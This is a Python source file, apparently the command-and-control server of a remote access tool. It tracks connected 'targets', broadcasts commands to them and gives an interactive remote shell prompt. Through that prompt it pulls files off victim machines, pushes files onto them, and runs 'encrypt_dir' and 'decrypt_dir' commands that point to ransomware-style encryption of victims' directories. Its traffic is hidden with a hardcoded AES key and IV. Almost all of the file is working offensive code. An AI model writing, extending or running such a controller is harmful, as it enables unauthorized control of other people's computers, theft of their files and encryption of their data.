import socket
import json
import base64
import threading
# Imports the colored function from the termcolor module for adding colored text in terminal outputs.
from termcolor import colored
import os
from Crypto.Cipher import AES # Imports the AES class from the PyCryptodome library for encryption and decryption.
from Crypto.Util.Padding import pad, unpad # Imports the pad and unpad functions for handling padding when encrypting and decrypting data with AES.

# Defines the AES key and initialization vector. These are byte strings required for AES encryption and decryption. The key is 32 bytes for AES-256, and the IV is 16 bytes.
AES_KEY = b"ThisIsA32ByteIVForAES256Encrypt!"
AES_IV = b"ThisIsA16ByteIV!"

# Defines the encrypt function to encrypt data.
def encrypt(data, key, iv):
    # Creates a new AES cipher object in CBC mode using the provided key and initialization vector (iv).
    cipher = AES.new(key, AES.MODE_CBC, iv)
    # Pads the data to a multiple of the AES block size, encodes it to UTF-8, and then encrypts it.
    encrypted_data = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
    # Encodes the encrypted data in base64 and decodes it to a UTF-8 string for easier transmission
    return base64.b64encode(encrypted_data).decode('utf-8')

# Defines the decrypt function to decrypt data.
def decrypt(encrypted_data, key, iv):
    # Creates a new AES cipher object in CBC mode using the provided key and iv.
    cipher = AES.new(key, AES.MODE_CBC, iv)
    # Decodes the encrypted data from base64, decrypts it, and then removes padding.
    decrypted_data = unpad(cipher.decrypt(base64.b64decode(encrypted_data)), AES.block_size)
    # Decodes the decrypted data to a UTF-8 string
    return decrypted_data.decode('utf-8')


# An empty list to store the IP addresses of connected targets.
ips = []
# An empty list to store the socket objects of connected targets.
targets = []
# A counter initialized to 0 to track the number of connected clients.
clients = 0
# A boolean flag to indicate when the server should stop running, initialized to False.
stop_server = False

# Defines the sendtoall function to send data to all connected target
def sendtoall(data):
    # Converts the data to a JSON string.
    json_data = json.dumps(data)
    # Iterates over all connected targets.
    for target in targets:
        try:
            # Encrypts the JSON string.
            encrypted_data = encrypt(json_data, AES_KEY, AES_IV)
            # Sends the encrypted data to the target, encoded in UTF-8.
            target.send(encrypted_data.encode('utf-8'))
        # If an error occurs, prints an error message and removes the target from the targets and ips lists.
        except Exception as e:
            print(f"[-] Failed to send data to: {target.getpeername()}: {e}")
            targets.remove(target)
            ips.remove(target.getpeername())

# Defines the send function to send data to a specific target.
def send(target, data):
    # Converts the data to a JSON string.
    json_data = json.dumps(data)
    # Encrypts the JSON string.
    encrypted_data = encrypt(json_data, AES_KEY, AES_IV)
    # Sends the encrypted data to the target, encoded in UTF-8.
    target.send(encrypted_data.encode("utf-8"))

# Defines the receive function to receive data from a specific target.
def receive(target):
    # Initializes an empty string to store the encrypted data.
    encrypted_data = ''
    # Starts an infinite loop to continuously receive data.
    while True:
        try:
            # Receives up to 1024 bytes of data from the target, decodes it from UTF-8, and appends it to encrypted_data.
            encrypted_data += target.recv(1024).decode("utf-8")
            # Decrypts the accumulated data and parses it as JSON, then returns the result.
            return json.loads(decrypt(encrypted_data, AES_KEY, AES_IV))
        # If a ValueError occurs (typically during JSON parsing), the loop continues to accumulate more data.
        except ValueError:
            continue
        # If any other error occurs, prints an error message and returns None.
        except Exception as e:
            print(f"[-] Error receiving data: {e}")
            return None

# Defines the print_table function to print a simple table.
def print_table(data):
    # Defines a list with a single header, "File".
    headers = ["File"]
    # Joins the header, a line of dashes, and the data into a single string with newline characters.
    table = "\n".join([f"{headers[0]}"] + ["-" * len(headers[0])] + data)
    # Prints the resulting table
    print(table)

# : Defines ANSI escape codes for red, green, and resetting the color. These are used to format terminal output with colors.
RED = "\033[91m"
GREEN = "\033[92m"
RESET = "\033[0m"

# Defines the run function to interact with a target.
def run(target, ip):
    # Starts an infinite loop to continuously process commands.
    while True:
        try:
            # Prompts the user for a command.
            command = input(f'Shell#~{ip}: ')
            # Sends the command to the target.
            send(target, command)
            # If the command is 'exit', prints a message and breaks the loop
            if command == "exit":
                print("[-] Returning to center...")
                break
            # If the command is 'cd', receives and prints the confirmation.
            elif command.startswith("cd") and len(command) > 1:
                confirmation = receive(target)
                print(confirmation)
            # If the command is 'download', receives the file data and saves it.
            elif command.startswith("download"):
                file_data = receive(target)
                if "file_data" in file_data:
                    with open(command[9:], "wb") as f:
                        f.write(base64.b64decode(file_data["file_data"]))
                elif "error" in file_data:
                    print(file_data["error"])
            # If the command is 'upload', reads the file and sends it to the target.
            elif command.startswith("upload"):
                file_path = command[7:]
                if os.path.exists(file_path):
                    with open(file_path, "rb") as f:
                        file_data = f.read()
                        send(target, {"action": "upload", "file_data": base64.b64encode(file_data).decode("utf-8"), "file_name": os.path.basename(file_path)})
                    response = receive(target)
                    print(response)
                else:
                    print("File does not exist.")
            # If the command is 'encrypt_dir', receives and prints progress messages.
            elif command.startswith("encrypt_dir"):
                while True:
                    progress = receive(target)
                    if "progress" in progress:
                        print(progress["progress"])
                    elif "message" in progress:
                        print(progress["message"])
                        break
            # If the command is 'decrypt_dir', receives and prints progress messages.
            elif command.startswith("decrypt_dir"):
                while True:
                    progress = receive(target)
                    if "progress" in progress:
                        print(progress["progress"])
                    elif "message" in progress:
                        print(progress["message"])
                        break

        except KeyboardInterrupt:
            break
        except Exception as e:
            print(f"[-] Error during command execution: {e}")
            break






